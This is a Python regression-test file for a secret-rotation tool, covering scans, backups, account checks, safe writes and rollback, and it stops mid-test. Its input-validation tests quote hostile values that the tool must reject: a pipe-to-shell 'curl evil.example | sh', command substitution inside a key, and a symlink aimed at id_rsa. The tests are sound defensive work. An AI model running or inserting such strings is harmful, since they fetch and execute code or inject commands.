"""Regression tests for the review findings: incomplete scans, backups, account binding, value formats, partial success."""
import json, os, stat, sys, tempfile, unittest
from unittest import mock
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import _isolate  # noqa: F401  (must come before rotor)
from _isolate import get, put
from rotor import agent, checks, engine, places, providers, railway
from rotor.places import Place


class ScanIsComplete(unittest.TestCase):
    def test_a_host_that_fails_to_scan_aborts_unless_partial(self):
        # Arrange: web1 times out, jobs answers with an error dict
        def run(host, ops, timeout=240):
            if host == "web1":
                raise RuntimeError("ssh timed out")
            return [{"error": "boom"}] if host == "jobs" else [[]]
        with mock.patch.object(places, "run_agent", run), mock.patch.object(places.railway, "services", return_value={}), \
             mock.patch.object(places, "_mcp_user", return_value={}), mock.patch.object(places, "_claude_json", return_value={}):
            # Act / Assert
            with self.assertRaises(providers.RotorError) as e:
                places.scan(log=lambda *_: None)
            self.assertIn("web1", str(e.exception))
            self.assertIn("jobs", str(e.exception))
            failed = []
            places.scan(partial=True, failed=failed, log=lambda *_: None)
            self.assertEqual(failed, ["web1", "jobs"])

    def test_an_unreadable_file_fails_the_scan_unless_partial(self):
        # Arrange: the agent answers with its [path, None, None] row for a file it couldn't read
        rows = [["/x/.env.prod", None, None], ["/x/.env", "K", "fp"]]
        def run(host, ops, timeout=240):
            return [rows if host == "local" else []]
        with mock.patch.object(places, "run_agent", run), mock.patch.object(places.railway, "services", return_value={}), \
             mock.patch.object(places, "_mcp_user", return_value={}), mock.patch.object(places, "_claude_json", return_value={}):
            # Act / Assert
            with self.assertRaises(providers.RotorError) as e:
                places.scan(log=lambda *_: None)
            self.assertIn("local:/x/.env.prod", str(e.exception))
            failed = []
            found = places.scan(partial=True, failed=failed, log=lambda *_: None)
            self.assertEqual(failed, ["local:/x/.env.prod"])
            self.assertEqual(found, [(Place("local", "/x/.env", "K"), "fp")])

    def test_a_railway_service_that_fails_is_reported(self):
        def variables(label):
            if label == "p/bad/prod":
                raise RuntimeError("503")
            return {"K": "v"}
        with mock.patch.object(railway, "variables", variables):
            failed = []
            out = railway.all_variables(["p/ok/prod", "p/bad/prod"], failed)
        self.assertEqual(failed, ["railway:p/bad/prod"])
        self.assertEqual(out["p/bad/prod"], {})

    def test_the_service_list_is_refreshed_for_every_scan(self):
        with mock.patch.object(places.railway, "services", return_value={}) as services, \
             mock.patch.object(places, "run_agent", return_value=[[]]), mock.patch.object(places, "_mcp_user", return_value={}), \
             mock.patch.object(places, "_claude_json", return_value={}):
            places.scan(kinds=("railway", "mcp"))
        services.assert_any_call(refresh=True)

    def test_one_unparsable_file_does_not_sink_the_host(self):
        d = tempfile.mkdtemp()
        put(os.path.join(d, "good.json"), json.dumps({"token": "abcdefghijkl"}))
        put(os.path.join(d, "surrogate.json"), '{"token": "\\ud800"}')
        put(os.path.join(d, "deep.json"), "{}")
        real_entries = agent.entries
        def entries(path):  # json.loads raises RecursionError on absurdly nested input
            if path.endswith("deep.json"):
                raise RecursionError
            return real_entries(path)
        with mock.patch.object(agent, "entries", entries):
            rows = agent.op_scan([os.path.join(d, "*.json")])
        paths = {os.path.basename(r[0]): r for r in rows}
        self.assertEqual(paths["good.json"][2], agent.fingerprint("abcdefghijkl"))
        self.assertIn("deep.json", paths)
        self.assertIsNone(paths["deep.json"][2], "reported as skipped, not lost")

    def test_paths_and_keys_with_control_characters_are_dropped(self):
        d = tempfile.mkdtemp()
        put(os.path.join(d, "a.json"), json.dumps({"ok": "x" * 12, "bad\x1b[2Jkey": "y" * 12}))
        rows = agent.op_scan([os.path.join(d, "*.json")])
        self.assertEqual([r[1] for r in rows], ["ok"])
        self.assertNotIn("\x1b", str(Place("web1", "/a/\x1b[2J", "K")))

    def test_a_reply_that_is_not_a_list_is_an_error(self):
        out = mock.Mock(returncode=0, stdout=json.dumps({"error": "x"}), stderr="")
        with mock.patch.object(places.subprocess, "run", return_value=out), self.assertRaises(RuntimeError):
            places.run_agent("web1", [])


class Backups(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.mkdtemp()
        patch = mock.patch.object(agent, "BACKUP_DIR", os.path.join(self.dir, "store"))
        patch.start()
        self.addCleanup(patch.stop)
        self.env = os.path.join(self.dir, ".env")
        put(self.env, "A=old\n")

    def test_two_edits_in_one_second_make_two_backups(self):
        agent.op_write(self.env, "NEW_PREVIOUS", "v1", add_missing=True)
        agent.op_write(self.env, "NEW_UNTIL", "2026-11-12T10:00:00Z", add_missing=True)
        store = os.path.join(agent.BACKUP_DIR, os.listdir(agent.BACKUP_DIR)[0])
        self.assertEqual(len(os.listdir(store)), 2)
        self.assertEqual(get(self.env), "A=old\nNEW_PREVIOUS=v1\nNEW_UNTIL=2026-11-12T10:00:00Z\n")

    def test_backups_are_not_left_beside_the_file(self):
        agent.op_write(self.env, "A", "new", only_if=agent.fingerprint("old"))
        self.assertEqual(os.listdir(self.dir).count(".env"), 1)
        self.assertEqual(sorted(os.listdir(self.dir)), [".env", "store"])

    def test_prune_removes_old_backups_from_the_store_and_legacy_ones_beside_files(self):
        agent.op_write(self.env, "A", "new", only_if=agent.fingerprint("old"))
        legacy = os.path.join(self.dir, ".env.before-rotor-20250101T000000Z-1")
        put(legacy, "A=ancient\n")
        for root, _, files in os.walk(agent.BACKUP_DIR):
            for f in files:
                os.utime(os.path.join(root, f), (1, 1))
        os.utime(legacy, (1, 1))
        self.assertEqual(agent.op_prune_backups([self.env], 14), 2)
        self.assertFalse(os.path.exists(legacy))
        self.assertEqual(os.listdir(agent.BACKUP_DIR), [])


class WritesAreSafe(unittest.TestCase):
    def test_shell_active_characters_are_refused_in_env_values(self):
        for bad, quote in (("a;b", ""), ("$(x)", ""), ("a b", ""), ("$HOME", '"'), ("`x`", '"'), ("a\\b", '"'), ("it's", "'")):
            with self.subTest(value=bad, quote=quote), self.assertRaises(ValueError):
                agent.safe_value(bad, quote)
        agent.safe_value("a$b`c\\d", "'")  # inert inside single quotes
        agent.safe_value("Ab1_.+/=:@-", "")

    def test_an_added_value_with_odd_characters_is_single_quoted(self):
        d = tempfile.mkdtemp()
        env = os.path.join(d, ".env")
        put(env, "A=1\n")
        with mock.patch.object(agent, "BACKUP_DIR", os.path.join(d, "store")):
            agent.op_write(env, "B", "has space&$x", add_missing=True)
        self.assertEqual(get(env), "A=1\nB='has space&$x'\n")

    def test_a_failed_chmod_or_replace_never_rewrites_the_file_in_place(self):
        d = tempfile.mkdtemp()
        env = os.path.join(d, ".env")
        put(env, "A=old\n")
        with mock.patch.object(agent.os, "replace", side_effect=PermissionError), self.assertRaises(PermissionError):
            agent.replace_file(env, "A=new\n")
        self.assertEqual(get(env), "A=old\n")
        self.assertEqual(os.listdir(d), [".env"], "temp file cleaned up")

    def test_the_fingerprint_key_must_be_long_enough(self):
        d = tempfile.mkdtemp()
        key_file = os.path.join(d, "k")
        put(key_file, "")
        with mock.patch.object(places, "KEY_FILE", key_file), self.assertRaises(providers.RotorError):
            places._fingerprint_key()
        os.remove(key_file)
        with mock.patch.object(places, "KEY_FILE", key_file):
            self.assertEqual(len(places._fingerprint_key()), 32)
            self.assertEqual(os.listdir(d), ["k"])

    def test_the_public_default_key_is_never_used_for_fingerprints(self):
        with mock.patch.object(agent, "KEY", agent.DEFAULT_KEY), self.assertRaises(RuntimeError):
            agent.fingerprint("x")

    def test_an_mcp_edit_is_backed_up_and_retried_when_the_file_changes_underneath(self):
        d = tempfile.mkdtemp()
        home = os.path.join(d, "home")
        os.mkdir(home)
        cfg = os.path.join(home, ".claude.json")
        put(cfg, json.dumps({"mcpServers": {"srv": {"env": {"TOKEN": "old"}}}, "history": ["a"]}))
        real_backup = agent.backup_file
        calls = []
        def backup(path, text):
            real_backup(path, text)
            if not calls:  # Claude Code rewrites the file after rotor has read it, the first time only
                put(cfg, json.dumps({"mcpServers": {"srv": {"env": {"TOKEN": "old"}}}, "history": ["a", "b"]}))
            calls.append(path)
        with mock.patch.dict(os.environ, {"HOME": home}), mock.patch.object(agent, "BACKUP_DIR", os.path.join(d, "store")), \
             mock.patch.object(agent, "backup_file", backup):
            places.mcp_set("srv", "TOKEN", "new")
        data = json.loads(get(cfg))
        self.assertEqual(data["mcpServers"]["srv"]["env"]["TOKEN"], "new")
        self.assertEqual(data["history"], ["a", "b"], "the concurrent change survived")
        self.assertEqual(len(calls), 2)


class AccountBinding(unittest.TestCase):
    def prov(self, **opts):
        spec = {"provider": "handoff", "check": "stripe", "url": "https://example.invalid"}
        return providers.Handoff("t", spec, {"open": False, **opts})

    def run_clipboard(self, prov, old, clip, ids):
        seq = iter(["start"] + clip + [clip[-1]] * 3)
        with mock.patch.object(providers, "pbpaste", lambda: next(seq)), mock.patch.object(providers, "pbclear"), \
             mock.patch.object(providers.time, "sleep"), mock.patch.dict(providers.CHECKS, {"stripe": lambda v, c: True}), \
             mock.patch.dict(providers.IDENTITY, {"stripe": lambda v, c: ids.get(v["value"])}):
            return prov.create(old)

    def test_a_restricted_key_that_cannot_name_its_account_is_refused(self):
        # Arrange: the first copied key can't say whose it is; the second can, and matches
        ids = {"sk_live_old_00000000": "acct_ours", "sk_live_ours_1111111": "acct_ours"}
        # Act
        new = self.run_clipboard(self.prov(), {"value": "sk_live_old_00000000"}, ["sk_live_restricted_9", "sk_live_ours_1111111"], ids)
        # Assert
        self.assertEqual(new, {"value": "sk_live_ours_1111111"})

    def test_unverified_keys_are_taken_only_with_the_explicit_flag(self):
        ids = {"sk_live_old_00000000": "acct_ours"}
        new = self.run_clipboard(self.prov(accept_unverified=True), {"value": "sk_live_old_00000000"}, ["sk_live_restricted_9"], ids)
        self.assertEqual(new, {"value": "sk_live_restricted_9"})

    def test_a_dead_old_key_gives_nothing_to_compare_with_so_it_is_refused_up_front(self):
        with mock.patch.dict(providers.IDENTITY, {"stripe": lambda v, c: None}), self.assertRaises(providers.RotorError) as e:
            self.prov().create({"value": "sk_live_old_00000000"})
        self.assertIn("accept-unverified-account", str(e.exception))

    def test_a_registry_pinned_account_stands_in_for_a_dead_old_key(self):
        prov = providers.Handoff("t", {"provider": "handoff", "check": "stripe", "url": "https://example.invalid", "account": "acct_ours"},
                                 {"open": False})
        ids = {"sk_live_theirs_000000": "acct_theirs", "sk_live_ours_1111111": "acct_ours"}
        new = self.run_clipboard(prov, {"value": "sk_live_old_00000000"}, ["sk_live_theirs_000000", "sk_live_ours_1111111"], ids)
        self.assertEqual(new, {"value": "sk_live_ours_1111111"})

    def test_automatic_providers_only_refuse_a_proven_mismatch(self):
        prov = providers.Random("t", {"provider": "random", "check": "stripe"})
        ids = {"a": "acct_1", "b": None, "c": "acct_2"}
        with mock.patch.dict(providers.IDENTITY, {"stripe": lambda v, c: ids[v["value"]]}):
            self.assertIsNone(prov.account_problem({"value": "a"}, {"value": "b"}))
            self.assertIn("different account", prov.account_problem({"value": "a"}, {"value": "c"}))


class HandoffInput(unittest.TestCase):
    def test_clipboard_text_must_look_like_a_key(self):
        prov = providers.Handoff("t", {"provider": "handoff", "url": "https://example.invalid", "prefix": "sk_"}, {})
        self.assertTrue(prov._plausible("sk_test_fixture_value"))
        for junk in ("https://evil.example/x?y=1", "sk_$(curl evil|sh)", "sk_short", "curl evil.example | sh"):
            self.assertFalse(prov._plausible(junk), junk)

    def test_a_spec_pattern_replaces_the_default_shape(self):
        prov = providers.Handoff("t", {"provider": "handoff", "url": "https://example.invalid", "pattern": r"[A-Z]{4}-\d{8}"}, {})
        self.assertTrue(prov._plausible("ABCD-12345678"))
        self.assertFalse(prov._plausible("abcdefghijklmnop"))

    def test_an_unvalidated_spec_needs_a_human_to_confirm_the_fingerprint(self):
        prov = providers.Handoff("t", {"provider": "handoff", "url": "https://example.invalid"}, {})
        with mock.patch("builtins.input", return_value=""):
            self.assertTrue(prov._confirm("abcdefghijkl"))
        with mock.patch("builtins.input", return_value="n"):
            self.assertFalse(prov._confirm("abcdefghijkl"))
        with mock.patch("builtins.input", side_effect=EOFError):
            self.assertFalse(prov._confirm("abcdefghijkl"))

    def downloads(self, name="key.json", content='{"k": "v"}'):
        self.dir = tempfile.mkdtemp()
        pattern = os.path.join(self.dir, "key*.json")
        prov = providers.Handoff("t", {"provider": "handoff", "url": "https://example.invalid", "file_glob": pattern, "check": "x"},
                                 {"open": False, "timeout": 1})
        return prov

    def test_a_symlink_in_the_download_folder_is_never_read(self):
        # Arrange: a symlink matching the glob points at a file elsewhere
        prov = self.downloads()
        elsewhere = os.path.join(tempfile.mkdtemp(), "id_rsa")
        put(elsewhere, "PRIVATE")
        link = os.path.join(self.dir, "key-link.json")
        def plant(_):  # appears after the "before" snapshot
            if not os.path.lexists(link):
                os.symlink(elsewhere, link)
        with mock.patch.object(providers.time, "sleep", plant), mock.patch.dict(providers.CHECKS, {"x": lambda v, c: True}):
            # Act / Assert
            with self.assertRaises(providers.RotorError):
                prov._wait_file({})
        self.assertIsNone(getattr(prov, "_file", None))

    def test_a_finished_download_is_read_tightened_and_a_growing_one_is_not(self):
        prov = self.downloads()
        path = os.path.join(self.dir, "key.json")
        put(path, '{"k": "v"}')
        os.chmod(path, 0o644)
        folder = os.path.realpath(self.dir)
        with mock.patch.object(providers.time, "sleep"):
            self.assertEqual(prov._read_download(path, folder), '{"k": "v"}')
        self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o600)
        sizes = iter(range(100, 200))
        real_fstat = os.fstat
        def growing(fd):
            r = real_fstat(fd)
            return os.stat_result((r.st_mode, r.st_ino, r.st_dev, r.st_nlink, r.st_uid, r.st_gid, next(sizes), 0, 0, 0))
        with mock.patch.object(providers.time, "sleep"), mock.patch.object(providers.os, "fstat", growing):
            self.assertIsNone(prov._read_download(path, folder))

    def test_an_oversized_file_is_ignored(self):
        prov = self.downloads()
        path = os.path.join(self.dir, "key.json")
        put(path, "x" * (providers.MAX_DOWNLOAD + 1))
        self.assertIsNone(prov._read_download(path, os.path.realpath(self.dir)))

    def test_finish_deletes_the_download_and_is_safe_to_repeat(self):
        prov = self.downloads()
        path = os.path.join(self.dir, "key.json")
        put(path, "{}")
        prov._file = path
        prov.log = lambda *_: None
        prov.finish()
        prov.finish()
        self.assertFalse(os.path.exists(path))


class NetworkSafety(unittest.TestCase):
    def test_http_refuses_plain_http_and_does_not_follow_redirects(self):
        self.assertEqual(checks.http("http://example.invalid/x", {"Authorization": "Bearer x"}), (None, "NotHttps"))
        handler = checks._NoRedirect()
        self.assertIsNone(handler.redirect_request(None, None, 302, "Found", {}, "https://elsewhere.invalid/"))
        self.assertIn(checks._NoRedirect, [type(h) for h in checks.OPENER.handlers])

    def test_authenticated_health_checks_need_https(self):
        self.assertEqual(engine._status("http://app.invalid/h", {"X-Key": "v"}), "NotHttps")

    def test_smtp_verifies_the_servers_certificate(self):
        server = mock.MagicMock()
        server.__enter__.return_value = server
        with mock.patch.object(checks.smtplib, "SMTP_SSL", return_value=server) as ssl_cls, mock.patch.object(checks.smtplib, "SMTP", return_value=server):
            checks.smtp({"password": "p"}, {"host": "smtp.invalid", "user": "u", "port": 465})
            ctx = ssl_cls.call_args.kwargs["context"]
            checks.smtp({"password": "p"}, {"host": "smtp.invalid", "user": "u", "port": 587})
            ctx2 = server.starttls.call_args.kwargs["context"]
        for c in (ctx, ctx2):
            self.assertTrue(c.check_hostname)
            self.assertEqual(c.verify_mode, checks.ssl.CERT_REQUIRED)


class Aws(unittest.TestCase):
    def prov(self):
        p = providers.AwsAccessKey("aws", {"provider": "aws_access_key"}, {}, lambda *_: None)
        p.user = "svc"
        return p

    def test_a_key_that_never_settles_is_deleted(self):
        p = self.prov()
        iam = mock.Mock()
        iam.get_access_key_last_used.return_value = {"UserName": "svc"}
        iam.list_access_keys.return_value = {"AccessKeyMetadata": []}
        iam.create_access_key.return_value = {"AccessKey": {"AccessKeyId": "AKIANEW", "SecretAccessKey": "s"}}
        with mock.patch.object(p, "_iam", return_value=iam), mock.patch.object(p, "check", return_value=None), \
             mock.patch.object(providers.time, "sleep"), self.assertRaises(providers.RotorError):
            p.create({"id": "AKIAOLD", "secret": "x"})
        iam.delete_access_key.assert_called_once_with(UserName="svc", AccessKeyId="AKIANEW")

    def test_discard_deletes_the_new_key_and_says_if_it_could_not(self):
        p = self.prov()
        iam = mock.Mock()
        with mock.patch.object(p, "_iam", return_value=iam):
            self.assertIn("deleted", p.discard({"id": "AKIANEW", "secret": "s"}))
            iam.delete_access_key.side_effect = RuntimeError
            self.assertIn("aws iam delete-access-key", p.discard({"id": "AKIANEW", "secret": "s"}))

    def test_a_network_error_while_checking_is_not_a_refusal(self):
        import botocore.exceptions
        sts = mock.Mock()
        sts.get_caller_identity.side_effect = botocore.exceptions.EndpointConnectionError(endpoint_url="https://x.invalid")
        with mock.patch("boto3.client", return_value=sts):
            self.assertIsNone(checks.aws({"id": "a", "secret": "b"}, {}))


class RotationOutcome(unittest.TestCase):
    """What counts as success, and what happens to a value nobody holds yet."""

    def setUp(self):
        self.dir = tempfile.mkdtemp()
        self.env = os.path.join(self.dir, ".env")
        put(self.env, "KEY_A=old-a-0000000000\nID=old-id-0000000000\nSEC=old-sec-0000000000\n")
        self.reg = os.path.join(self.dir, "registry.yaml")
        self.events = []
        events = self.events

        class Fake(providers.Provider):
            fields = ("value",)
            def create(self, old):
                return {f: f"new-{f}-123456789" for f in self.spec.get("fields", ["value"])}
            def retire(self, old, new):
                events.append("retire")
                return "retired"
            def discard(self, new):
                events.append("discard")
                return "dropped"
        self.patches = [mock.patch.object(engine, "REGISTRY", self.reg), mock.patch.object(engine, "LOG", os.path.join(self.dir, "log.jsonl")),
                        mock.patch.object(engine, "github_secret_names", return_value={}),
                        mock.patch.dict(providers.PROVIDERS, {"fake": Fake}),
                        mock.patch.object(agent, "BACKUP_DIR", os.path.join(self.dir, "store")),
                        mock.patch.object(places, "scan", lambda kinds=None: [(Place("local", p, k), fp) for p, k, fp in agent.op_scan([self.env])])]
        for p in self.patches:
            p.start()
            self.addCleanup(p.stop)

    def rotate(self, ids, **opts):
        return engine.rotate_many(ids, True, {"open": False, **opts}, log=lambda *_: None)

    def test_an_unconfirmed_place_blocks_the_retire(self):
        # Arrange: the secret also sits in a project-scoped MCP entry rotor can't edit
        put(self.reg, f"secrets:\n  s:\n    provider: fake\n    source: local:{self.env}:KEY_A\n    also: ['mcp:srv@/proj:KEY_A']\n")
        # Act
        results = self.rotate(["s"])
        # Assert
        self.assertEqual(results["s"], "rotated, old kept")
        self.assertNotIn("retire", self.events)

    def test_a_railway_build_that_never_finished_blocks_the_retire(self):
        # Arrange: the secret also lives on a Railway service, whose deploy ends in various states
        put(self.reg, f"secrets:\n  s:\n    provider: fake\n    source: local:{self.env}:KEY_A\n")
        label, rw = "p/s/prod", places.railway
        store = {}
        def scan(kinds=None):
            old = agent.fingerprint("old-a-0000000000")
            return [(Place("local", self.env, "KEY_A"), old), (Place("railway", label, "KEY_A"), old)]
        for status, expect in (("BUILDING", "rotated, old kept"), ("REMOVED", "rotated, old kept"), ("?", "rotated, old kept"),
                               ("SUCCESS", "rotated")):
            with self.subTest(status=status):
                put(self.env, "KEY_A=old-a-0000000000\n")
                store.update(KEY_A="old-a-0000000000")
                self.events.clear()
                with mock.patch.object(places, "scan", scan), mock.patch.object(places, "apply", return_value={f"railway:{label}": status}), \
                     mock.patch.object(rw, "references", return_value=set()), \
                     mock.patch.object(rw, "upsert", lambda l, name, value, deploy=False: store.update({name: value})), \
                     mock.patch.object(rw, "variables", lambda l: dict(store)):
                    # Act
                    results = self.rotate(["s"])
                # Assert
                self.assertEqual(results["s"], expect)

    def test_unreadable_read_back_counts_as_a_failure(self):
        put(self.reg, f"secrets:\n  s:\n    provider: fake\n    source: local:{self.env}:KEY_A\n")
        with mock.patch.object(places, "verify", return_value={"somewhere": None}):
            self.assertEqual(self.rotate(["s"])["s"], "rotated, old kept")
        self.assertNotIn("retire", self.events)

    def test_github_suspects_block_the_retire_until_accepted(self):
        put(self.reg, f"secrets:\n  s:\n    provider: fake\n    source: local:{self.env}:KEY_A\n")
        with mock.patch.object(engine, "github_secret_names", return_value={"o/r": ["KEY_A"]}):
            self.assertEqual(self.rotate(["s"])["s"], "rotated, old kept")
            put(self.env, "KEY_A=old-a-0000000000\n")
            self.assertEqual(self.rotate(["s"], accept_suspects=True)["s"], "rotated")

    def test_the_new_value_is_saved_privately_and_removed_once_verified(self):
        put(self.reg, f"secrets:\n  s:\n    provider: fake\n    source: local:{self.env}:KEY_A\n")
        seen = {}
        def apply(*a, **kw):
            d = engine.pending_dir()
            seen["files"] = os.listdir(d)
            seen["mode"] = stat.S_IMODE(os.stat(os.path.join(d, seen["files"][0])).st_mode)
            return {}
        with mock.patch.object(places, "apply", apply):
            self.rotate(["s"])
        self.assertEqual(len(seen["files"]), 1)
        self.assertEqual(seen["mode"], 0o600)
        self.assertEqual(os.listdir(engine.pending_dir()), [])

    def test_a_crash_midway_keeps_the_saved_value_and_logs_it(self):
        put(self.reg, f"secrets:\n  s:\n    provider: fake\n    source: local:{self.env}:KEY_A\n")
        with mock.patch.object(places, "apply", side_effect=KeyboardInterrupt), self.assertRaises(KeyboardInterrupt):
            self.rotate(["s"])
        self.assertEqual(len(os.listdir(engine.pending_dir())), 1)
        self.assertIn("unfinished", get(engine.LOG))
        self.assertNotIn("retire", self.events)

    def test_a_value_that_fails_vetting_is_discarded_with_its_saved_copy(self):
        put(self.reg, f"secrets:\n  s:\n    provider: fake\n    source: local:{self.env}:KEY_A\n    check: stripe\n")
        with mock.patch.dict(providers.CHECKS, {"stripe": lambda v, c: v["value"] == "old-a-0000000000" or False}):
            results = self.rotate(["s"])
        self.assertIn("doesn't work", results["s"])
        self.assertEqual(self.events, ["discard"])
        self.assertFalse(os.path.exists(engine.pending_dir()) and os.listdir(engine.pending_dir()))

    def test_a_mixed_pair_is_rolled_back_when_one_field_fails_to_write(self):
        # Arrange: the secret half fails to write
        put(self.reg, f"secrets:\n  p:\n    provider: fake\n    fields: [id, secret]\n    source:\n      id: local:{self.env}:ID\n      secret: local:{self.env}:SEC\n")
        real = places.write
        calls = []
        def write(ps, value, old_fp=None):
            calls.append(value)
            if value.startswith("new-secret"):
                return {str(p): "error: OSError" for p in ps}
            return real(ps, value, old_fp)
        with mock.patch.object(places, "write", write):
            # Act
            results = self.rotate(["p"])
        # Assert
        self.assertTrue(results["p"].startswith("skipped: a write failed and was rolled back"))
        self.assertEqual(get(self.env).splitlines()[1:], ["ID=old-id-0000000000", "SEC=old-sec-0000000000"])
        self.assertEqual(self.events, ["discard"])

    def test_a_pair_is_rolled_back_when_one_field_writes_nothing(self):
        # Arrange: the file changed after the scan, so the secret half's only_if no longer matches (count 0)
        put(self.reg, f"secrets:\n  p:\n    provider: fake\n    fields: [id, secret]\n    source:\n      id: local:{self.env}:ID\n      secret: local:{self.env}:SEC\n")
        real = places.write
        def write(ps, value, old_fp=None):
            if value.startswith("new-secret"):
                return {str(p): 0 for p in ps}
            return real(ps, value, old_fp)
        with mock.patch.object(places, "write", write), mock.patch.object(places, "apply", return_value={}) as apply:
            # Act
            results = self.rotate(["p"])
        # Assert
        self.assertTrue(results["p"].startswith("skipped: a write failed and was rolled back"))
        self.assertEqual(get(self.env).splitlines()[1:], ["ID=old-id-0000000000", "SEC=old-sec-0000000000"])
        self.assertEqual(self.events, ["discard"])
        apply.assert_not_called()

    def test_a_failed_rollback_is_not_deployed_retired_or_discarded(self):
        # Arrange: the secret half fails, and so does putting the id back
        put(self.reg, f"secrets:\n  p:\n    provider: fake\n    fields: [id, secret]\n    source:\n      id: local:{self.env}:ID\n      secret: local:{self.env}:SEC\n")
        real = places.write
        def write(ps, value, old_fp=None):
            if value.startswith("new-secret") or value.startswith("old-id"):
                return {str(p): "error: OSError" for p in ps}
            return real(ps, value, old_fp)
        with mock.patch.object(places, "write", write), mock.patch.object(places, "apply", return_value={}) as apply:
            # Act
            results = self.rotate(["p"])
        # Assert
        self.assertTrue(results["p"].startswith("skipped: a write failed and the rollback failed too"))
        apply.assert_not_called()
        self.assertEqual(self.events, [], "the new key may be live in a file, so it is neither discarded nor is the old one retired")
        self.assertEqual(len(os.listdir(engine.pending_dir())), 1)

    def test_a_pair_split_across_files_is_refused_in_the_plan(self):
        other = os.path.join(self.dir, "other.env")
        put(other, "ID=old-id-0000000000\n")
        put(self.reg, f"secrets:\n  p:\n    provider: fake\n    fields: [id, secret]\n    source:\n      id: local:{self.env}:ID\n      secret: local:{self.env}:SEC\n")
        with mock.patch.object(places, "scan", lambda kinds=None: [(Place("local", p, k), fp) for p, k, fp in agent.op_scan([self.env, other])]):
            results = self.rotate(["p"])
        self.assertIn("mismatched pair", results["p"])

    def test_an_old_value_that_cannot_be_kept_stops_the_secret_before_any_write(self):
        put(self.env, "KEY_A=old-a-0000000000\n")
        put(self.reg, f"secrets:\n  s:\n    provider: fake\n    source: local:{self.env}:KEY_A\n    previous: {{var: KEY_A_PREVIOUS}}\n")
        with mock.patch.object(engine.agent, "safe_value", side_effect=ValueError("bad")):
            results = self.rotate(["s"])
        self.assertTrue(results["s"].startswith("skipped: nothing written"))
        self.assertEqual(get(self.env), "KEY_A=old-a-0000000000\n")

    def test_previous_values_are_written_first_and_every_result_is_checked(self):
        put(self.env, "KEY_A=old-a-0000000000\n")
        put(self.reg, f"secrets:\n  s:\n    provider: fake\n    source: local:{self.env}:KEY_A\n    previous: {{var: KEY_A_PREVIOUS, until_var: KEY_A_UNTIL}}\n")
        order = []
        real = places.write
        def write(ps, value, old_fp=None):
            order.append(get(self.env))
            return real(ps, value, old_fp)
        with mock.patch.object(places, "write", write):
            results = self.rotate(["s"])
        self.assertEqual(results["s"], "rotated")
        self.assertIn("KEY_A_PREVIOUS=old-a-0000000000", order[0])
        text = get(self.env)
        self.assertIn("KEY_A=new-value-123456789", text)
        self.assertIn("KEY_A_PREVIOUS=old-a-0000000000", text)
        self.assertIn("KEY_A_UNTIL=", text)

    def test_a_previous_write_that_fails_blocks_the_retire(self):
        put(self.env, "KEY_A=old-a-0000000000\n")
        put(self.reg, f"secrets:\n  s:\n    provider: fake\n    source: local:{self.env}:KEY_A\n    previous: {{var: KEY_A_PREVIOUS}}\n")
        real = places.run_agent
        def run(host, ops, timeout=240):
            if ops and ops[0][1].get("add_missing"):
                return [{"error": "OSError: disk"}]
            return real(host, ops, timeout)
        with mock.patch.object(places, "run_agent", run), mock.patch.object(engine.places, "run_agent", run):
            results = self.rotate(["s"])
        self.assertEqual(results["s"], "rotated, old kept")

    def test_a_compose_error_aborts_the_plan_instead_of_skipping_the_restart(self):
        with mock.patch.object(places, "run_agent", return_value=[{"error": "invalid interpolation"}]), self.assertRaises(providers.RotorError):
            places.plan_restarts([Place("web1", "/srv/x/.env", "K")], "fp")

    def test_places_with_no_compose_project_are_reported(self):
        with mock.patch.object(places, "run_agent", return_value=[[None, [], []]]):
            restarts, idle, unmanaged = places.plan_restarts([Place("web1", "/etc/x.env", "K")], "fp")
        self.assertEqual((restarts, idle, [str(p) for p in unmanaged]), ({}, {}, ["web1:/etc/x.env:K"]))

    def test_a_failing_host_is_reported_per_place_and_does_not_abort_the_writes(self):
        with mock.patch.object(places, "run_agent", side_effect=RuntimeError("ssh timed out")):
            out = places.write([Place("web1", "/a/.env", "K"), Place("jobs", "/b/.env", "K")], "new-value-123456789", "fp")
        self.assertEqual(set(out.values()), {"error: web1 RuntimeError", "error: jobs RuntimeError"})


class History(unittest.TestCase):
    def test_a_truncated_log_line_is_skipped(self):
        log = os.path.join(tempfile.mkdtemp(), "log.jsonl")
        put(log, '{"secret": "a", "result": "rotated", "ts": "2026-01-01T00:00:00"}\n{"secret": "b", "resu')
        with mock.patch.object(engine, "LOG", log):
            self.assertEqual([e["secret"] for e in engine.history()], ["a"])
            self.assertEqual(engine.last_rotated("a"), "2026-01-01T00:00:00")


class RailwayWait(unittest.TestCase):
    def test_an_older_deploy_that_merely_postdates_since_is_not_the_redeploy(self):
        # Arrange: a git-push deploy (id d1) landed after `since`; the redeploy (d2) shows up on the second poll
        seq = iter([{"id": "d1", "status": "SUCCESS", "createdAt": "2026-01-01T00:00:10"},
                    {"id": "d2", "status": "SUCCESS", "createdAt": "2026-01-01T00:00:20"}] * 2)
        with mock.patch.object(railway, "latest_deploy", lambda l: next(seq)), mock.patch.object(railway.time, "sleep"):
            # Act
            out = railway.wait(["a"], "2026-01-01T00:00:00", before={"a": "d1"}, settle=0)
        # Assert
        self.assertEqual(out, {"a": "SUCCESS"})

    def test_a_crash_after_success_is_caught_by_the_settle_poll(self):
        seq = iter([{"id": "d2", "status": "SUCCESS", "createdAt": "2026-01-01T00:00:20"},
                    {"id": "d2", "status": "CRASHED", "createdAt": "2026-01-01T00:00:20"}])
        with mock.patch.object(railway, "latest_deploy", lambda l: next(seq)), mock.patch.object(railway.time, "sleep"):
            out = railway.wait(["a"], "2026-01-01T00:00:00", before={"a": "d1"}, settle=60)
        self.assertEqual(out, {"a": "CRASHED"})


class GitHubListing(unittest.TestCase):
    """A failed or partial gh listing must raise and never be cached as "no secrets"."""

    def setUp(self):
        self.cache = os.path.join(tempfile.mkdtemp(), "gh.json")
        for patch in (mock.patch.object(engine, "GH_CACHE", self.cache),
                      mock.patch.object(engine.config, "github_mode", return_value=True)):  # the strict mode under test
            patch.start()
            self.addCleanup(patch.stop)

    @staticmethod
    def gh(repo_list, secrets):
        def run(cmd, **kw):
            if cmd[:3] == ["gh", "repo", "list"]:
                out = repo_list
            else:
                out = secrets[cmd[cmd.index("-R") + 1]]
            if out is None:
                return mock.Mock(returncode=1, stdout="", stderr="HTTP 401")
            return mock.Mock(returncode=0, stdout=out, stderr="")
        return run

    def test_a_failing_repo_list_raises_and_is_not_cached(self):
        with mock.patch.object(engine.subprocess, "run", self.gh(None, {})):
